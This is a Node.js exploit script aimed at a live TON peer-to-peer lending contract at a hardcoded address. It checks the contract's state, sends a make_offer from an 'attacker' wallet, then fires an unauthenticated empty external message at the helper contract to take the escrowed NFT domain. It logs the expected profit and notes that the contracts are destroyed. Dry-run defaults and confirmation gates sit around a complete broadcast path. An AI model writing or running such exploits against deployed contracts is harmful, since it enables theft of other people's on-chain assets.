#!/usr/bin/env node
// EX-319 OOIA P2P lending — TON chain-native script.
// Default mode is DRY_RUN=1: preflight reads + unsigned message construction only.
// Broadcast requires DRY_RUN=0 plus explicit CONFIRM_BROADCAST / ACKNOWLEDGE_NO_GO env.
// Reads mnemonic ONLY from env (TON_MNEMONIC); never prints keys/secrets.
import {
  TonClient,
  WalletContractV4,
  internal,
  external,
  beginCell,
  storeMessage,
  Cell,
  Address,
  SendMode,
  toNano,
} from '@ton/ton';
import { mnemonicToPrivateKey } from '@ton/crypto';

const TON_KEY = Address.parse('UQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAJKZ');
const MASTER = Address.parse(process.env.MASTER_ADDRESS || 'EQAboKdDr5w2vB-Z2FoRPeunrvycBdwVOK9V4Wy6re07hF1m');
const MASTER_CODE_HASH = 'xBf368R5dVA0Tp+M0Zerf90k3R1nbz5Oq89w4PwdHf4=';
const EXPECTED_NFT_NAME = 'satoshifriends88.ton';
const API = process.env.TONCENTER_RPC_URL || 'https://toncenter.com/api/v2/jsonRPC';
const API_KEY = process.env.TONCENTER_API_KEY || undefined;
const DRY_RUN = (process.env.DRY_RUN ?? '1') !== '0';
const client = new TonClient({ endpoint: API, apiKey: API_KEY });

function addrEq(a, b) { return a.equals(b); }

async function readMaster() {
  const res = await client.runMethod(MASTER, 'get_contract_data');
  const r = res.stack;
  const owner = r.readAddress();
  const nft = r.readAddress();
  const jetton = r.readAddress();
  const active = r.readBigNumber();
  const offerAccept = r.readBigNumber();
  const offers = r.readCellOpt();
  const amount = r.readBigNumber();
  const duration = r.readBigNumber();
  const apr = r.readBigNumber();
  const helperCode = r.readCell();
  const platform = r.readAddress();
  const platformFee = r.readBigNumber();
  const currentHelperId = r.readBigNumber();
  return { owner, nft, jetton, active, offerAccept, offers, amount, duration, apr, helperCode, platform, platformFee, currentHelperId };
}

async function readNftOwner(nft) {
  const res = await client.runMethod(nft, 'get_nft_data');
  const r = res.stack;
  r.readBigNumber(); // init?
  r.readBigNumber(); // index
  r.readAddress(); // collection
  const owner = r.readAddress();
  return owner;
}

async function helperAddress(attacker, helperId) {
  const res = await client.runMethod(MASTER, 'get_helper_address', [
    { type: 'slice', cell: beginCell().storeAddress(TON_KEY).endCell() },
    { type: 'slice', cell: beginCell().storeAddress(attacker).endCell() },
    { type: 'int', value: helperId },
  ]);
  return res.stack.readAddress();
}

function makeOfferBody(attacker, offerAmount, aprAmount, duration) {
  return beginCell()
    .storeUint(0x2c504e2d, 32) // op::make_offer
    .storeUint(0n, 64) // query_id
    .storeAddress(attacker)
    .storeCoins(offerAmount)
    .storeCoins(aprAmount)
    .storeUint(duration, 64)
    .endCell();
}

async function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

async function main() {
  const info = await client.getMasterchainInfo();
  await sleep(1100);
  const state = await client.getContractState(MASTER);
  if (state.state !== 'active' || !state.code) throw new Error(`master not active (${state.state})`);
  const codeCell = Cell.fromBoc(state.code)[0];
  const codeHash = codeCell.hash().toString('base64');
  if (codeHash !== MASTER_CODE_HASH) throw new Error(`ABORT: master code hash changed: ${codeHash}`);

  await sleep(1100);
  const m = await readMaster();
  await sleep(1100);
  const nftOwner = await readNftOwner(m.nft);

  if (m.active !== 1n) throw new Error(`ABORT: master active=${m.active} (expected 1)`);
  if (m.offerAccept !== 0n) throw new Error(`ABORT: master offer_accept=${m.offerAccept} (not open; attacker cannot make_offer)`);
  if (!addrEq(m.jetton, TON_KEY)) throw new Error('ABORT: master jetton_wallet is not native TON sentinel');
  if (!addrEq(nftOwner, MASTER)) throw new Error(`ABORT: master no longer owns nft (owner=${nftOwner.toString()})`);

  const maxOfferTon = Number(process.env.MAX_OFFER_TON || '10');
  const offerAmount = m.amount;
  if (offerAmount > toNano(String(maxOfferTon))) throw new Error(`ABORT: required offer ${Number(offerAmount) / 1e9} TON exceeds MAX_OFFER_TON=${maxOfferTon}`);
  const aprAmount = m.apr;
  const duration = m.duration;
  const offerValue = offerAmount + toNano('0.2'); // 0.2 TON buffer for compute/action fees; excess returned by master

  let attacker;
  let derived = false;
  if (!DRY_RUN) {
    const mnemonic = (process.env.TON_MNEMONIC || '').trim();
    if (!mnemonic) throw new Error('ABORT: set TON_MNEMONIC env for broadcast');
    if (process.env.CONFIRM_BROADCAST !== 'YES_I_UNDERSTAND_EX319') throw new Error('ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX319');
    if (process.env.ACKNOWLEDGE_NO_GO !== 'YES_I_UNDERSTAND_EX319_DUST') throw new Error('ABORT: NO-GO package; set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_EX319_DUST only if you accept $0.045 dust profit');
    const kp = await mnemonicToPrivateKey(mnemonic.split(/\s+/));
    const wallet = WalletContractV4.create({ workchain: 0, publicKey: kp.publicKey });
    attacker = wallet.address;
    derived = true;
    globalThis.__wallet = wallet;
    globalThis.__kp = kp;
    if (process.env.ATTACKER_ADDRESS && !Address.parse(process.env.ATTACKER_ADDRESS).equals(attacker)) {
      throw new Error('ABORT: ATTACKER_ADDRESS does not match TON_MNEMONIC wallet');
    }
  } else {
    attacker = Address.parse(process.env.ATTACKER_ADDRESS || 'EQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAM9c');
  }

  await sleep(1100);
  const helper = await helperAddress(attacker, m.currentHelperId);
  const offerBody = makeOfferBody(attacker, offerAmount, aprAmount, duration);
  const extMsg = external({ to: helper, body: new Cell() });
  const extBoc = beginCell().store(storeMessage(extMsg)).endCell().toBoc();

  const summary = {
    mode: DRY_RUN ? 'DRY_RUN' : 'BROADCAST',
    latest_masterchain_seqno: info.latestSeqno,
    master: MASTER.toString(),
    master_code_hash: codeHash,
    master_balance_lamports: state.balance.toString(),
    master_balance_ton: (Number(state.balance) / 1e9).toString(),
    master_owner: m.owner.toString(),
    nft: m.nft.toString(),
    nft_owner: nftOwner.toString(),
    active: m.active.toString(),
    offer_accept: m.offerAccept.toString(),
    required_offer_ton: (Number(offerAmount) / 1e9).toString(),
    required_apr_ton: (Number(aprAmount) / 1e9).toString(),
    loan_duration_seconds: duration.toString(),
    current_helper_id: m.currentHelperId.toString(),
    expected_helper: helper.toString(),
    make_offer_attached_ton: (Number(offerValue) / 1e9).toString(),
    make_offer_body_boc_base64: offerBody.toBoc().toString('base64'),
    helper_external_empty_body_boc_base64: extBoc.toString('base64'),
    attacker_used: attacker.toString(),
    attacker_derived_from_env: derived,
    expected_sandbox_net_ton: '0.066382364',
    expected_sandbox_net_usd_at_pin_price: '0.04494',
    note: 'NO-GO economics: on-chain net +0.066382364 TON (~$0.045); round-trip ETH<->TON fixed costs ~$0.66 -> ETH-treasury net ~-$0.62; NFT domain has no observable bid/listing.'
  };
  console.log(JSON.stringify(summary, null, 2));

  if (DRY_RUN) {
    console.log('DRY-RUN complete: no key used, no message sent.');
    return;
  }

  // Broadcast path (only after env gates above).
  const wallet = globalThis.__wallet;
  const kp = globalThis.__kp;
  const opened = client.open(wallet);
  const bal = await opened.getBalance();
  if (bal < offerValue + toNano('0.05')) throw new Error(`ABORT: wallet balance ${bal} too low for ${offerValue + toNano('0.05')}`);
  const seqno = await opened.getSeqno();
  const before = await client.getBalance(attacker);
  console.log(`Broadcast: sending make_offer to ${MASTER.toString()} with ${Number(offerValue) / 1e9} TON (seqno=${seqno}); key not printed.`);
  await opened.sendTransfer({
    seqno,
    secretKey: kp.secretKey,
    sendMode: SendMode.PAY_GAS_SEPARATELY,
    messages: [internal({ to: MASTER, value: offerValue, body: offerBody, bounce: true })],
  });

  // Wait for helper deployment with 10 TON offer.
  let helperActive = false;
  for (let i = 0; i < 30; i++) {
    await sleep(2000);
    try {
      const hs = await client.getContractState(helper);
      if (hs.state === 'active' && hs.balance > toNano('9')) { helperActive = true; break; }
    } catch (_) {}
  }
  if (!helperActive) throw new Error(`ABORT: helper ${helper.toString()} not funded active after 60s`);

  // Verify helper belongs to our offer before external trigger.
  const hRes = await client.runMethod(helper, 'get_contract_data');
  const hr = hRes.stack;
  hr.readBigNumber(); // is_active
  hr.readBigNumber(); // helper_id
  const hMaster = hr.readAddress();
  hr.readAddress(); // jetton_wallet
  hr.readAddress(); // owner_jetton_wallet
  hr.readBigNumber(); // paid_amount
  const hOwner = hr.readAddress();
  if (!addrEq(hMaster, MASTER) || !addrEq(hOwner, attacker)) throw new Error('ABORT: helper owner/master mismatch');

  console.log('Broadcast: sending unauthenticated external empty message to helper...');
  await client.sendFile(extBoc);

  let nftOwnerAfter = null;
  for (let i = 0; i < 30; i++) {
    await sleep(2000);
    try {
      nftOwnerAfter = await readNftOwner(m.nft);
      if (addrEq(nftOwnerAfter, attacker)) break;
    } catch (_) {}
  }
  const after = await client.getBalance(attacker);
  if (!nftOwnerAfter || !addrEq(nftOwnerAfter, attacker)) throw new Error(`FAILED: NFT owner ${nftOwnerAfter?.toString()} != attacker`);
  console.log(JSON.stringify({
    status: 'BROADCAST_COMPLETE',
    attacker: attacker.toString(),
    nft: m.nft.toString(),
    nft_owner_after: nftOwnerAfter.toString(),
    attacker_balance_before_lamports: before.toString(),
    attacker_balance_after_lamports: after.toString(),
    net_delta_lamports: (after - before).toString(),
    expected_net_lamports: '66382364',
    warning: 'Profit is dust (~$0.045) and below $5; do not repeat; master/helper destroyed.',
  }, null, 2));
}

main().catch((e) => { console.error(e.message || e); process.exit(1); });
